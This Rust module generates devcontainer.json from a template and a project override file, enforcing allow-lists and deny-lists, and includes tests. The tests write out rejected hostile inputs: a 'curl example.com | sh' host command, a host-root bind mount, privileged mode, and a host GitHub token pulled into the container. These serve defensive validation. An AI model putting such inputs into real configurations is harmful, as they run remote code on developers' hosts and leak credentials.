//! #741: the project's own files beside sgw's.
//!
//! sgw writes `.devcontainer/`'s base files (`templates::FILES`) and rewrites them on every
//! `sgw update`; a project's changes live in files sgw never writes once they exist:
//!
//! - `compose.local.yml`: listed last in `dockerComposeFile`, merged over sgw's compose files by
//!   Compose itself. Always there, because Dev Containers stops on a listed file that is missing.
//! - `Dockerfile.local`: selected in `compose.local.yml` (`services.dev.build.dockerfile`), in
//!   place of sgw's Dockerfile; it starts with `ARG SGW_BASE` / `FROM ${SGW_BASE}`, and the value
//!   comes from sgw's docker-compose.yml.
//! - `devcontainer.local.json`: devcontainer.json has no override file of its own, so sgw
//!   generates devcontainer.json from its template and this file (`generate`): objects merged
//!   key by key, arrays added to, the project's value wins. Only the settings in `ALLOWED` and
//!   the VS Code extensions and settings (`DENIED_SETTINGS` aside) can be set from it.
//! - `scripts/post-create.local.sh`: run at the end of sgw's post-create.sh.
//!
//! sgw.toml's `[local]` records the sha of the `devcontainer.local.json` devcontainer.json was
//! last generated from, so a change since is said (`local_drift`).

use std::path::Path;

use serde_yaml_ng::Value;

pub const DEVCONTAINER_JSON: &str = ".devcontainer/devcontainer.json";
pub const DEVCONTAINER_LOCAL: &str = ".devcontainer/devcontainer.local.json";
pub const COMPOSE_LOCAL: &str = ".devcontainer/compose.local.yml";
/// The name a compose file list (a container's `config_files` label) carries it under.
pub const COMPOSE_LOCAL_NAME: &str = "compose.local.yml";
pub const DOCKERFILE_LOCAL: &str = ".devcontainer/Dockerfile.local";
pub const POST_CREATE_LOCAL: &str = ".devcontainer/scripts/post-create.local.sh";
/// What sgw.toml's `[local]` records for a `devcontainer.local.json` that is not there.
pub const NONE: &str = "none";

/// #741: the top-level settings `devcontainer.local.json` may set, each whole. Everything else
/// stays the template's: the file sits in the workspace, which dev can write, and
/// devcontainer.json is read by VS Code on the host. Left out on purpose:
///
/// - what ties dev to the gateway's compose stack and to sgw's start-up (`dockerComposeFile`,
///   `service`, `workspaceFolder`, `remoteUser`, `postStartCommand`, `waitFor`, …)
/// - what runs on the host or reaches it (`initializeCommand`, `appPort`, `shutdownAction`)
/// - what changes the container: `features` (a feature's metadata adds privileges and mounts),
///   `hostRequirements` (`gpu` hands dev the host's GPUs),
///   `mounts`, `runArgs`, `privileged`, `capAdd`, `securityOpt`, `containerEnv`,
///   `containerUser`, `updateRemoteUserUID`, `overrideCommand`. These belong in
///   compose.local.yml or Dockerfile.local, where sgw sees them.
///
/// `forwardPorts` takes port numbers only: `"service:port"` would forward to the host a port of
/// another service of the stack, the gateway's included.
pub const ALLOWED: &[&str] = &[
    "name",
    "forwardPorts",
    "portsAttributes",
    "otherPortsAttributes",
    "remoteEnv",
    "onCreateCommand",
    "updateContentCommand",
    "postCreateCommand",
    "postAttachCommand",
];

/// Under `customizations`, the project may set `vscode.extensions` and `vscode.settings`; of the
/// settings, none of these: the Dev Containers and remote extensions run on the host and read
/// their settings from here, and the Git ones keep the host's credentials out of dev (#392). A
/// prefix ending in `.` covers every key under it; the others are the key itself. Matched on
/// the dotted key VS Code reads, however it is spelled (`"dev": {"containers": {…}}`).
pub const DENIED_SETTINGS: &[&str] = &[
    "dev.containers.",
    "remote.",
    "git.terminalAuthentication",
    "github.gitAuthentication",
];

/// What expands to the host's values when VS Code reads devcontainer.json: refused in any
/// string of `devcontainer.local.json`, so nothing of the host's environment or paths reaches
/// dev through it. `${env:…}` is the older spelling of `${localEnv:…}`.
pub const HOST_VARIABLES: &[&str] = &["${localEnv", "${env:", "${localWorkspaceFolder"];

const SETTINGS_AT: [&str; 3] = ["customizations", "vscode", "settings"];

/// A dotted VS Code setting the project may not set.
pub fn denied_setting(key: &str) -> bool {
    DENIED_SETTINGS.iter().any(|d| match d.strip_suffix('.') {
        Some(prefix) => key == prefix || key.starts_with(d),
        None => key == *d,
    })
}

/// How far the project may set what is at `path` of devcontainer.json.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum Access {
    /// the whole value
    Yes,
    /// what is inside it, key by key
    Inside,
    No,
}

fn access(path: &[String]) -> Access {
    let p: Vec<&str> = path.iter().map(String::as_str).collect();
    match p.as_slice() {
        [] | ["customizations"] | ["customizations", "vscode"] => Access::Inside,
        [k] if ALLOWED.contains(k) => Access::Yes,
        ["customizations", "vscode", "extensions"] => Access::Yes,
        // each setting is judged by its dotted keys (`refused_settings`)
        ["customizations", "vscode", "settings"] => Access::Inside,
        _ => Access::No,
    }
}

fn get_path<'a>(v: &'a Value, path: &[String]) -> Option<&'a Value> {
    path.iter().try_fold(v, |v, k| v.get(k.as_str()))
}

fn key_string(k: &Value) -> String {
    match k {
        Value::String(s) => s.clone(),
        other => serde_yaml_ng::to_string(other)
            .unwrap_or_default()
            .trim()
            .to_string(),
    }
}

/// A settings object as the dotted keys VS Code reads and their values: `{"a": {"b": 1}}` and
/// `{"a.b": 1}` are both `a.b`. An object that is a setting's value (`"x.y": {"sound": "on"}`)
/// comes out as its leaves, which is enough to tell a denied key.
fn flatten_settings(prefix: &str, v: &Value, out: &mut Vec<(String, Value)>) {
    match v {
        Value::Mapping(m) if !m.is_empty() => {
            for (k, v) in m {
                let k = key_string(k);
                let key = if prefix.is_empty() {
                    k
                } else {
                    format!("{prefix}.{k}")
                };
                flatten_settings(&key, v, out);
            }
        }
        v => out.push((prefix.to_string(), v.clone())),
    }
}

/// What `local` sets that the project may not, against the template `base`, as dotted paths: a
/// setting outside `ALLOWED` whose value is not the template's, a denied VS Code setting whose
/// value is not the template's, and a `forwardPorts` that is not port numbers.
pub fn refused(base: &Value, local: &Value) -> Vec<String> {
    let mut hits = Vec::new();
    split(base, local, &mut Vec::new(), &mut hits, false);
    hits
}

/// #741: what of `local` the project may set (`refused` and `host_values` say the rest), and
/// the paths of what is left out. `--migrate` keeps the first and lists the second.
pub fn allowed_part(base: &Value, local: &Value) -> (Value, Vec<String>) {
    let mut hits = Vec::new();
    let kept = split(base, local, &mut Vec::new(), &mut hits, true)
        .unwrap_or_else(|| Value::Mapping(serde_yaml_ng::Mapping::new()));
    (kept, hits)
}

/// `local` at `path` without what the project may not set, each left out noted in `hits`; with
/// `host`, also without a unit whose strings name the host (`host_values`).
fn split(
    base: &Value,
    local: &Value,
    path: &mut Vec<String>,
    hits: &mut Vec<String>,
    host: bool,
) -> Option<Value> {
    let at = |path: &[String], sub: &str| -> String {
        let mut p = path.join(".");
        if !sub.is_empty() {
            if !p.is_empty() {
                p.push('.');
            }
            p.push_str(sub);
        }
        p
    };
    let host_hits = |v: &Value, path: &[String]| -> Vec<String> {
        if !host {
            return Vec::new();
        }
        host_values(v).iter().map(|h| at(path, h)).collect()
    };
    let same_as_base = |path: &[String], v: &Value| get_path(base, path) == Some(v);
    if path.as_slice() == SETTINGS_AT {
        let Value::Mapping(m) = local else {
            if same_as_base(path, local) {
                return Some(local.clone());
            }
            hits.push(path.join("."));
            return None;
        };
        let mut ours = Vec::new();
        if let Some(b) = get_path(base, path) {
            flatten_settings("", b, &mut ours);
        }
        let mut out = serde_yaml_ng::Mapping::new();
        for (k, v) in m {
            let key = key_string(k);
            let mut theirs = Vec::new();
            flatten_settings(&key, v, &mut theirs);
            let mut bad: Vec<String> = theirs
                .iter()
                .filter(|(dotted, v)| {
                    denied_setting(dotted) && !ours.iter().any(|(o, ov)| o == dotted && ov == v)
                })
                .map(|(dotted, _)| at(path, dotted))
                .collect();
            path.push(key);
            bad.extend(host_hits(v, path));
            path.pop();
            if bad.is_empty() {
                out.insert(k.clone(), v.clone());
            } else {
                hits.extend(bad);
            }
        }
        return Some(Value::Mapping(out));
    }
    match access(path) {
        Access::Yes => {
            // a forwarded port of another service of the stack
            let ports_ok = !path_is(path, &["forwardPorts"])
                || local
                    .as_sequence()
                    .is_some_and(|s| s.iter().all(|p| matches!(p, Value::Number(_))));
            if !ports_ok {
                hits.push(path.join("."));
                return None;
            }
            let h = host_hits(local, path);
            if h.is_empty() {
                Some(local.clone())
            } else {
                hits.extend(h);
                None
            }
        }
        Access::Inside => match local {
            Value::Mapping(m) => {
                let mut out = serde_yaml_ng::Mapping::new();
                for (k, v) in m {
                    path.push(key_string(k));
                    if let Some(kept) = split(base, v, path, hits, host) {
                        out.insert(k.clone(), kept);
                    }
                    path.pop();
                }
                Some(Value::Mapping(out))
            }
            v if same_as_base(path, v) => Some(v.clone()),
            _ => {
                hits.push(path.join("."));
                None
            }
        },
        Access::No if same_as_base(path, local) => Some(local.clone()),
        Access::No => {
            hits.push(path.join("."));
            None
        }
    }
}

fn path_is(path: &[String], want: &[&str]) -> bool {
    path.len() == want.len() && path.iter().zip(want).all(|(a, b)| a == b)
}

/// The dotted paths of `local` whose string (or key) names one of `HOST_VARIABLES`.
pub fn host_values(local: &Value) -> Vec<String> {
    fn names(s: &str) -> bool {
        HOST_VARIABLES.iter().any(|h| s.contains(h))
    }
    fn walk(v: &Value, path: &mut Vec<String>, hits: &mut Vec<String>) {
        match v {
            Value::String(s) if names(s) => hits.push(path.join(".")),
            Value::Mapping(m) => {
                for (k, v) in m {
                    let k = key_string(k);
                    let bad_key = names(&k);
                    path.push(k);
                    if bad_key {
                        hits.push(path.join("."));
                    } else {
                        walk(v, path, hits);
                    }
                    path.pop();
                }
            }
            Value::Sequence(s) => {
                for (i, v) in s.iter().enumerate() {
                    path.push(i.to_string());
                    walk(v, path, hits);
                    path.pop();
                }
            }
            Value::Tagged(t) => walk(&t.value, path, hits),
            _ => {}
        }
    }
    let mut hits = Vec::new();
    walk(local, &mut Vec::new(), &mut hits);
    hits
}

/// The first lines of a devcontainer.json generated with a `devcontainer.local.json`.
pub const GENERATED_HEADER: &str = "\
// Written by sgw from its template and devcontainer.local.json: `sgw update --apply` writes it
// again. Do not edit it; change devcontainer.local.json instead (docs/template.md).
";

#[derive(Debug, PartialEq, Eq)]
pub enum GenError {
    /// the file is not JSON (with comments and trailing commas allowed): the parser's words
    Unreadable(String),
    /// not an object at the top
    NotAnObject,
    /// what it sets that the project may not, as dotted paths
    Protected(Vec<String>),
    /// where it names the host's environment or paths (`HOST_VARIABLES`), as dotted paths
    HostValues(Vec<String>),
}

impl GenError {
    /// One line for the operator, naming the file.
    pub fn line(&self) -> String {
        match self {
            GenError::Unreadable(e) => crate::i18n::tf(
                "sgw.local.unreadable",
                &[("file", DEVCONTAINER_LOCAL), ("error", e)],
            ),
            GenError::NotAnObject => {
                crate::i18n::tf("sgw.local.not_object", &[("file", DEVCONTAINER_LOCAL)])
            }
            GenError::Protected(keys) => crate::i18n::tf(
                "sgw.local.protected",
                &[("file", DEVCONTAINER_LOCAL), ("keys", &keys.join(", "))],
            ),
            GenError::HostValues(keys) => crate::i18n::tf(
                "sgw.local.host_values",
                &[("file", DEVCONTAINER_LOCAL), ("keys", &keys.join(", "))],
            ),
        }
    }
}

/// JSON with comments (`//`, `/* */`) and trailing commas, as VS Code reads devcontainer.json,
/// turned into plain JSON. Strings are copied as they are, `//` inside one included.
pub fn strip_jsonc(text: &str) -> String {
    let chars: Vec<char> = text.chars().collect();
    let mut out = String::with_capacity(text.len());
    let mut i = 0;
    while i < chars.len() {
        let c = chars[i];
        if c == '"' {
            out.push(c);
            i += 1;
            while i < chars.len() {
                out.push(chars[i]);
                if chars[i] == '\\' && i + 1 < chars.len() {
                    out.push(chars[i + 1]);
                    i += 2;
                    continue;
                }
                i += 1;
                if chars[i - 1] == '"' {
                    break;
                }
            }
            continue;
        }
        if c == '/' && chars.get(i + 1) == Some(&'/') {
            while i < chars.len() && chars[i] != '\n' {
                i += 1;
            }
            continue;
        }
        if c == '/' && chars.get(i + 1) == Some(&'*') {
            i += 2;
            while i < chars.len() && !(chars[i] == '*' && chars.get(i + 1) == Some(&'/')) {
                i += 1;
            }
            i += 2;
            continue;
        }
        if c == ',' {
            // a trailing comma: the next thing that is not a space or a comment closes
            let mut j = i + 1;
            loop {
                while j < chars.len() && chars[j].is_whitespace() {
                    j += 1;
                }
                if chars.get(j) == Some(&'/') && chars.get(j + 1) == Some(&'/') {
                    while j < chars.len() && chars[j] != '\n' {
                        j += 1;
                    }
                    continue;
                }
                if chars.get(j) == Some(&'/') && chars.get(j + 1) == Some(&'*') {
                    j += 2;
                    while j < chars.len() && !(chars[j] == '*' && chars.get(j + 1) == Some(&'/')) {
                        j += 1;
                    }
                    j += 2;
                    continue;
                }
                break;
            }
            if matches!(chars.get(j), Some('}') | Some(']')) {
                i += 1;
                continue;
            }
        }
        out.push(c);
        i += 1;
    }
    out
}

/// A JSONC document as a value whose objects keep their keys' order. Parsed as YAML, of which
/// JSON is a subset, because the YAML mapping keeps the order and serde_json's map does not.
pub fn parse_jsonc(text: &str) -> Result<Value, String> {
    let plain = strip_jsonc(text);
    if plain.trim().is_empty() {
        return Err("empty".into());
    }
    // JSON only: a document YAML reads but JSON does not (a bare word, a block mapping) is not
    // what VS Code would read either
    serde_json::from_str::<serde_json::Value>(&plain).map_err(|e| e.to_string())?;
    serde_yaml_ng::from_str::<Value>(&plain).map_err(|e| e.to_string())
}

/// `local` merged into `base`: objects key by key, arrays added to (each item once), anything
/// else replaced. What the project may set is `refused`'s to judge, before.
fn merge(base: &mut Value, local: &Value) {
    match (base, local) {
        (Value::Mapping(b), Value::Mapping(l)) => {
            for (k, v) in l {
                match b.get_mut(k) {
                    Some(existing) => merge(existing, v),
                    None => {
                        b.insert(k.clone(), v.clone());
                    }
                }
            }
        }
        (Value::Sequence(b), Value::Sequence(l)) => {
            for item in l {
                if !b.contains(item) {
                    b.push(item.clone());
                }
            }
        }
        (b, l) => *b = l.clone(),
    }
}

/// devcontainer.json as sgw writes it: the template as it is when the project has no
/// `devcontainer.local.json` (`local` None), else the two merged, under `GENERATED_HEADER`.
pub fn generate(template: &str, local: Option<&str>) -> Result<String, GenError> {
    let Some(local) = local else {
        return Ok(template.to_string());
    };
    let mut base = parse_jsonc(template).map_err(GenError::Unreadable)?;
    let local = parse_jsonc(local).map_err(GenError::Unreadable)?;
    if !matches!(local, Value::Mapping(_)) {
        return Err(GenError::NotAnObject);
    }
    let host = host_values(&local);
    if !host.is_empty() {
        return Err(GenError::HostValues(host));
    }
    let hits = refused(&base, &local);
    if !hits.is_empty() {
        return Err(GenError::Protected(hits));
    }
    merge(&mut base, &local);
    let json =
        serde_json::to_string_pretty(&base).map_err(|e| GenError::Unreadable(e.to_string()))?;
    Ok(format!("{GENERATED_HEADER}{json}\n"))
}

/// The project's `devcontainer.local.json`, when it has one. Read once by a command that
/// generates devcontainer.json from it and records it (`sha_of`): dev can write the file in
/// between two reads. One that is there and cannot be read as text is an error, not "none".
pub fn read_local(root: &Path) -> Result<Option<String>, GenError> {
    match std::fs::read(root.join(DEVCONTAINER_LOCAL)) {
        Ok(bytes) => String::from_utf8(bytes)
            .map(Some)
            .map_err(|e| GenError::Unreadable(e.to_string())),
        Err(e) if e.kind() == std::io::ErrorKind::NotFound => Ok(None),
        Err(e) => Err(GenError::Unreadable(e.to_string())),
    }
}

/// What sgw.toml's `[local]` records for a `devcontainer.local.json` read as `text`.
pub fn sha_of(text: Option<&str>) -> String {
    match text {
        Some(t) => super::sgwtoml::sha256_hex(t.as_bytes()),
        None => NONE.to_string(),
    }
}

/// What sgw.toml's `[local]` records for the project's `devcontainer.local.json` as it is now.
pub fn local_sha(root: &Path) -> String {
    match std::fs::read(root.join(DEVCONTAINER_LOCAL)) {
        Ok(bytes) => super::sgwtoml::sha256_hex(&bytes),
        Err(_) => NONE.to_string(),
    }
}

/// `devcontainer.local.json` changed since sgw last generated devcontainer.json from it: its sha
/// against sgw.toml's `[local]`. A project without the record (written before #741, or by an
/// older sgw) and without the file has nothing to say.
pub fn local_drift(root: &Path, recorded: Option<&super::sgwtoml::SgwToml>) -> bool {
    let rec = recorded
        .and_then(|r| r.local.as_ref())
        .and_then(|l| l.get(DEVCONTAINER_LOCAL))
        .map(String::as_str)
        .unwrap_or(NONE);
    rec != local_sha(root)
}

/// The Dockerfile `compose.local.yml` builds dev from (`services.dev.build.dockerfile`, under
/// its `context` when it names one), relative to `.devcontainer/`. None when the file is not
/// there, does not parse, or leaves sgw's Dockerfile.
pub fn dev_dockerfile(compose_local: &str) -> Option<String> {
    let doc: Value = serde_yaml_ng::from_str(compose_local).ok()?;
    let untag = |v: &Value| -> Value {
        match v {
            Value::Tagged(t) => t.value.clone(),
            v => v.clone(),
        }
    };
    let build = untag(doc.get("services")?.get("dev")?.get("build")?);
    let Value::String(file) = untag(build.get("dockerfile")?) else {
        return None;
    };
    match build.get("context").map(untag) {
        Some(Value::String(c)) if c != "." && !Path::new(&file).is_absolute() => {
            Some(Path::new(&c).join(&file).display().to_string())
        }
        _ => Some(file),
    }
}

/// #741: what a Dockerfile.local in use lacks: the base from sgw.toml's version
/// (`FROM ${SGW_BASE}`, not a tag of its own, which `sgw update` never moves) and the lines that
/// install the AI tools.
pub fn dockerfile_local_lacks(text: &str) -> Vec<&'static str> {
    let mut out = Vec::new();
    let froms_base = text.lines().any(|l| {
        let l = l.trim();
        l.starts_with("FROM") && (l.contains("${SGW_BASE}") || l.contains("$SGW_BASE"))
    });
    if !froms_base {
        out.push("FROM ${SGW_BASE}");
    }
    if !text.contains("sgw-install-ai") {
        out.push("RUN sgw-install-ai");
    }
    out
}

/// #741: whether devcontainer.json's `dockerComposeFile` lists compose.local.yml.
pub fn lists_compose_local(devcontainer_json: &str) -> bool {
    parse_jsonc(devcontainer_json)
        .ok()
        .and_then(|v| v.get("dockerComposeFile").cloned())
        .is_some_and(|v| match v {
            Value::Sequence(s) => s.iter().any(|f| f.as_str() == Some(COMPOSE_LOCAL_NAME)),
            Value::String(f) => f == COMPOSE_LOCAL_NAME,
            _ => false,
        })
}

#[cfg(test)]
mod tests {
    use super::*;

    const TEMPLATE: &str =
        include_str!("../../templates/devcontainer/.devcontainer/devcontainer.json");

    #[test]
    fn no_local_file_is_the_template_byte_for_byte() {
        assert_eq!(generate(TEMPLATE, None).unwrap(), TEMPLATE);
    }

    #[test]
    fn jsonc_comments_and_trailing_commas_go_and_strings_stay() {
        let text = "{\n  // a comment\n  \"url\": \"https://example.com/a//b\", /* block */\n  \"list\": [1, 2,],\n  \"s\": \"a \\\" // b\",\n}\n";
        let v = parse_jsonc(text).unwrap();
        assert_eq!(v["url"], Value::String("https://example.com/a//b".into()));
        assert_eq!(v["s"], Value::String("a \" // b".into()));
        assert_eq!(v["list"].as_sequence().unwrap().len(), 2);
        // where JSON read as YAML could part ways: tabs for indent, escapes, a key YAML reads
        // as something else unquoted
        let tabs = "{\n\t\"a\": {\n\t\t\"b\": \"x\\ty\\u00e9\\/z\"\n\t},\n\t\"on\": \"yes\",\n\t\"n\": 1.5e3\n}\n";
        let v = parse_jsonc(tabs).unwrap();
        assert_eq!(v["a"]["b"], Value::String("x\ty\u{e9}/z".into()));
        assert_eq!(v["on"], Value::String("yes".into()));
        let back: serde_json::Value =
            serde_json::from_str(&serde_json::to_string(&v).unwrap()).unwrap();
        let direct: serde_json::Value = serde_json::from_str(&strip_jsonc(tabs)).unwrap();
        assert_eq!(back, direct, "the same document as JSON reads it");
        assert!(parse_jsonc("name: x\n").is_err(), "YAML is not JSON");
        assert!(parse_jsonc("").is_err());
        assert!(parse_jsonc("{\"a\": }").is_err());
    }

    #[test]
    fn the_project_s_settings_are_merged_in_and_keep_the_template_s_order() {
        let local = r#"{
          // the project's own
          "name": "example | Dev",
          "customizations": {
            "vscode": {
              "extensions": ["rust-lang.rust-analyzer", "Anthropic.claude-code"],
              "settings": { "editor.tabSize": 4, "terminal.integrated.visualBell": "none" }
            }
          },
          "forwardPorts": [3000],
        }"#;
        let out = generate(TEMPLATE, Some(local)).unwrap();
        assert!(out.starts_with(GENERATED_HEADER), "{out}");
        let v = parse_jsonc(&out).unwrap();
        assert_eq!(v["name"], Value::String("example | Dev".into()));
        let ext: Vec<&str> = v["customizations"]["vscode"]["extensions"]
            .as_sequence()
            .unwrap()
            .iter()
            .map(|e| e.as_str().unwrap())
            .collect();
        assert_eq!(
            ext,
            [
                "Anthropic.claude-code",
                "esbenp.prettier-vscode",
                "rust-lang.rust-analyzer"
            ]
        );
        let settings = &v["customizations"]["vscode"]["settings"];
        assert_eq!(settings["editor.tabSize"], Value::Number(4.into()));
        assert_eq!(
            settings["terminal.integrated.visualBell"],
            Value::String("none".into())
        );
        assert_eq!(
            settings["dev.containers.dockerCredentialHelper"],
            Value::Bool(false)
        );
        assert_eq!(v["forwardPorts"].as_sequence().unwrap().len(), 1);
        // the template's keys first, in its order, then the project's new ones
        let keys: Vec<&str> = v
            .as_mapping()
            .unwrap()
            .keys()
            .map(|k| k.as_str().unwrap())
            .collect();
        assert_eq!(keys.first(), Some(&"name"));
        assert_eq!(keys.last(), Some(&"forwardPorts"));
        let dc: Vec<&str> = v["dockerComposeFile"]
            .as_sequence()
            .unwrap()
            .iter()
            .map(|e| e.as_str().unwrap())
            .collect();
        assert_eq!(
            dc,
            [
                "docker-compose.yml",
                "docker-compose.relay.yml",
                "docker-compose.plugins.yml",
                "compose.local.yml"
            ]
        );
        // and the same twice: the output is stable
        assert_eq!(generate(TEMPLATE, Some(local)).unwrap(), out);
    }

    #[test]
    fn a_protected_setting_is_refused_by_its_path() {
        for (local, path) in [
            (r#"{"postStartCommand": "echo hi"}"#, "postStartCommand"),
            (
                r#"{"dockerComposeFile": ["mine.yml"]}"#,
                "dockerComposeFile",
            ),
            (r#"{"remoteUser": "root"}"#, "remoteUser"),
            (
                r#"{"customizations": {"vscode": {"settings": {"github.gitAuthentication": true}}}}"#,
                "customizations.vscode.settings.github.gitAuthentication",
            ),
            // replacing the object that holds them
            (
                r#"{"customizations": {"vscode": {"settings": "none"}}}"#,
                "customizations.vscode.settings",
            ),
            (r#"{"customizations": []}"#, "customizations"),
            // what runs on the host, or hands dev more of it
            (
                r#"{"initializeCommand": "curl example.com | sh"}"#,
                "initializeCommand",
            ),
            (
                r#"{"mounts": ["source=/,target=/host,type=bind"]}"#,
                "mounts",
            ),
            (r#"{"privileged": true}"#, "privileged"),
            // anything not in the allow-list: a feature's metadata can add privileges and mounts
            (r#"{"features": {"./local-feature": {}}}"#, "features"),
            (
                r#"{"features": {"ghcr.io/devcontainers/features/docker-in-docker:2": {}}}"#,
                "features",
            ),
            (r#"{"containerUser": "root"}"#, "containerUser"),
            (r#"{"hostRequirements": {"gpu": true}}"#, "hostRequirements"),
            (r#"{"updateRemoteUserUID": false}"#, "updateRemoteUserUID"),
            (r#"{"appPort": [8080]}"#, "appPort"),
            (r#"{"containerEnv": {"A": "1"}}"#, "containerEnv"),
            (r#"{"workspaceFolder": "/"}"#, "workspaceFolder"),
            (
                r#"{"customizations": {"codespaces": {"openFiles": []}}}"#,
                "customizations.codespaces",
            ),
            // a port of another service of the stack
            (
                r#"{"forwardPorts": [3000, "sekimore-gw:8080"]}"#,
                "forwardPorts",
            ),
            // the host-side extensions' settings, however spelled
            (
                r#"{"customizations": {"vscode": {"settings": {"remote.localPortHost": "allInterfaces"}}}}"#,
                "customizations.vscode.settings.remote.localPortHost",
            ),
            (
                r#"{"customizations": {"vscode": {"settings": {"dev": {"containers.dockerCredentialHelper": true}}}}}"#,
                "customizations.vscode.settings.dev.containers.dockerCredentialHelper",
            ),
            (
                r#"{"customizations": {"vscode": {"settings": {"dev.containers": {"dockerSocketPath": "/x"}}}}}"#,
                "customizations.vscode.settings.dev.containers.dockerSocketPath",
            ),
            // nested, as VS Code reads a dotted key
            (
                r#"{"customizations": {"vscode": {"settings": {"dev": {"containers": {"dockerCredentialHelper": true}}}}}}"#,
                "customizations.vscode.settings.dev.containers.dockerCredentialHelper",
            ),
            (
                r#"{"customizations": {"vscode": {"settings": {"github": {"gitAuthentication": true}}}}}"#,
                "customizations.vscode.settings.github.gitAuthentication",
            ),
        ] {
            match generate(TEMPLATE, Some(local)) {
                Err(GenError::Protected(keys)) => {
                    assert_eq!(keys, vec![path.to_string()], "{local}")
                }
                other => panic!("{local}: {other:?}"),
            }
        }
        // the same value as the template's is no change
        assert!(generate(
            TEMPLATE,
            Some(r#"{"remoteUser": "vscode", "service": "dev"}"#)
        )
        .is_ok());
        // a template setting given back as it is, nested or flat
        assert!(generate(
            TEMPLATE,
            Some(
                r#"{"customizations": {"vscode": {"settings": {"github": {"gitAuthentication": false}, "editor.tabSize": 2}}}}"#
            )
        )
        .is_ok());
        assert_eq!(generate(TEMPLATE, Some("[]")), Err(GenError::NotAnObject));
        assert!(matches!(
            generate(TEMPLATE, Some("{")),
            Err(GenError::Unreadable(_))
        ));
    }

    #[test]
    fn the_host_s_environment_and_paths_are_refused_anywhere() {
        for (local, path) in [
            (
                r#"{"remoteEnv": {"TOKEN": "${localEnv:GITHUB_TOKEN}"}}"#,
                "remoteEnv.TOKEN",
            ),
            // the escape JSON decodes to the same string
            (
                r#"{"remoteEnv": {"H": "\u0024{localEnv:HOME}"}}"#,
                "remoteEnv.H",
            ),
            (r#"{"remoteEnv": {"H": "${env:HOME}"}}"#, "remoteEnv.H"),
            (
                r#"{"postCreateCommand": ["echo", "${localWorkspaceFolderBasename}"]}"#,
                "postCreateCommand.1",
            ),
            (
                r#"{"postAttachCommand": {"a": "cat ${localWorkspaceFolder}/x"}}"#,
                "postAttachCommand.a",
            ),
            (r#"{"name": "${localEnv:USER}"}"#, "name"),
            (
                r#"{"remoteEnv": {"${localEnv:X}": "1"}}"#,
                "remoteEnv.${localEnv:X}",
            ),
        ] {
            match generate(TEMPLATE, Some(local)) {
                Err(GenError::HostValues(keys)) => {
                    assert_eq!(keys, vec![path.to_string()], "{local}")
                }
                other => panic!("{local}: {other:?}"),
            }
        }
        // what expands in dev is fine
        assert!(generate(
            TEMPLATE,
            Some(r#"{"remoteEnv": {"P": "${containerEnv:PATH}:/opt/bin"}}"#)
        )
        .is_ok());
    }

    #[test]
    fn the_dev_dockerfile_is_read_through_compose_s_tags() {
        let with = "services:\n  dev:\n    build:\n      dockerfile: Dockerfile.local\n      args:\n        PYTHON_VERSION: \"3.12.8\"\n";
        assert_eq!(dev_dockerfile(with).as_deref(), Some("Dockerfile.local"));
        let tagged = "services:\n  dev:\n    build: !override\n      context: .\n      dockerfile: Dockerfile.local\n    ports: !reset []\n";
        assert_eq!(dev_dockerfile(tagged).as_deref(), Some("Dockerfile.local"));
        let template = include_str!("../../templates/devcontainer/.devcontainer/compose.local.yml");
        assert_eq!(dev_dockerfile(template), None, "comments only");
        assert_eq!(dev_dockerfile(""), None);
        assert_eq!(dev_dockerfile("services:\n  dev:\n    build: .\n"), None);
        let ctx = "services:\n  dev:\n    build:\n      context: ..\n      dockerfile: .devcontainer/Dockerfile.local\n";
        assert_eq!(
            dev_dockerfile(ctx).as_deref(),
            Some("../.devcontainer/Dockerfile.local")
        );
    }

    #[test]
    fn a_dockerfile_local_keeps_the_base_and_the_ai_tools() {
        let good = "# syntax=docker/dockerfile:1.7\nARG SGW_BASE\nFROM ${SGW_BASE}\nUSER root\nRUN sgw-install-ai\n";
        assert!(dockerfile_local_lacks(good).is_empty());
        let pinned = "FROM ghcr.io/amakata/sgw-devcontainer-base:0.3.1\nRUN sgw-install-ai\n";
        assert_eq!(dockerfile_local_lacks(pinned), ["FROM ${SGW_BASE}"]);
        // a later stage from it counts; the word in a comment does not
        let bare = "ARG SGW_BASE\n# FROM ${SGW_BASE}\nFROM debian\n";
        assert_eq!(
            dockerfile_local_lacks(bare),
            ["FROM ${SGW_BASE}", "RUN sgw-install-ai"]
        );
    }

    #[test]
    fn compose_local_is_listed_when_dockercomposefile_names_it() {
        assert!(lists_compose_local(TEMPLATE));
        // named in a comment only (the template's header does), or not at all
        let without = TEMPLATE.replace(", \"compose.local.yml\"]", "]");
        assert!(without.contains("compose.local.yml"));
        assert!(!lists_compose_local(&without));
        assert!(!lists_compose_local("not json"));
    }
}
